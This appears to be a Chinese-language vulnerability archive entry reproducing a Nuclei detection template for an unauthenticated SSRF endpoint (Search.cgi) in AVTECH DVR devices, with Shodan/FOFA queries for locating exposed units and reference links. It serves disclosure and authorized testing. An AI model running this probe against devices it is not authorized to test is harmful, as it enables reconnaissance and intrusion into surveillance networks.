---
title: 'avtech-dvr-ssrf: AVTECH DVR - SSRF'
cve: ''
severity: 中危
type: ''
vendor: ''
product: AVTECH DVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-dvr-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/pnbvGnXuo9Mk3AEkPuWVIfEM6fTW4aLkg5jUM-Wq0X4R1CabuB2IbAM651BI7RCorf4qTbQqpgyx4A
references:
- https://s4e.io/tools/avtech-dvr-ssrf-vulnerability-detection-scanner
- https://nvd.nist.gov/vuln/detail/CVE-2025-34051
- https://www.exploit-db.com/exploits/40500
- https://cve.imfht.com/detail/CVE-2025-34051?lang=en
- https://vulnerability.circl.lu/vuln/cve-2025-34051
- https://vuldb.com/?id.314550
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-dvr-ssrf.yaml
- https://www.exploit-db.com/exploits/27942
- https://seclists.org/fulldisclosure/2016/Oct/36
- https://vulncheck.com/advisories/avtech-ipcamera-nvr-dvr-mulitple-vulns
---

# avtech-dvr-ssrf: AVTECH DVR - SSRF

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pnbvGnXuo9Mk3AEkPuWVIfEM6fTW4aLkg5jUM-Wq0X4R1CabuB2IbAM651BI7RCorf4qTbQqpgyx4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：AVTECH DVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AVTECH DVR device, Search.cgi can be accessed directly. Search.cgi is responsible for searching and accessing cameras in the local network. Search.cgi provides the cgi_query function.

## PoC

```yaml
id: avtech-dvr-ssrf

info:
  name: AVTECH DVR - SSRF
  author: ritikchaddha
  severity: medium
  description: |
    AVTECH DVR device, Search.cgi can be accessed directly. Search.cgi is responsible for searching and accessing cameras in the local network. Search.cgi provides the cgi_query function.
  classification:
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"login" product:"Avtech"
    fofa-query: app="AVTECH-视频监控"
  tags: ssrf,avtech,unauth,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/nobody/Search.cgi?action=scan"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Search.Device'
          - 'Proto='
          - 'IPAddress='
        condition: and

      - type: word
        part: header
        words:
          - text/plain

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203952a49f2cfc9d438d183af557461af429664f589f02bc21260edbc822387e26022100cb6645f6a7001bf0ac62cb84a9971a46ba66c094f657bb97dea0caf7ac39f9ed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avtech-dvr-ssrf-avtech-dvr-ssrf.yaml`](../../pocs/2025/2025_avtech-dvr-ssrf-avtech-dvr-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-dvr-ssrf.yaml
- https://s4e.io/tools/avtech-dvr-ssrf-vulnerability-detection-scanner
- https://nvd.nist.gov/vuln/detail/CVE-2025-34051
- https://www.exploit-db.com/exploits/40500
- https://cve.imfht.com/detail/CVE-2025-34051?lang=en
- https://vulnerability.circl.lu/vuln/cve-2025-34051
- https://vuldb.com/?id.314550
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-dvr-ssrf.yaml
- https://www.exploit-db.com/exploits/27942
- https://seclists.org/fulldisclosure/2016/Oct/36
- https://vulncheck.com/advisories/avtech-ipcamera-nvr-dvr-mulitple-vulns
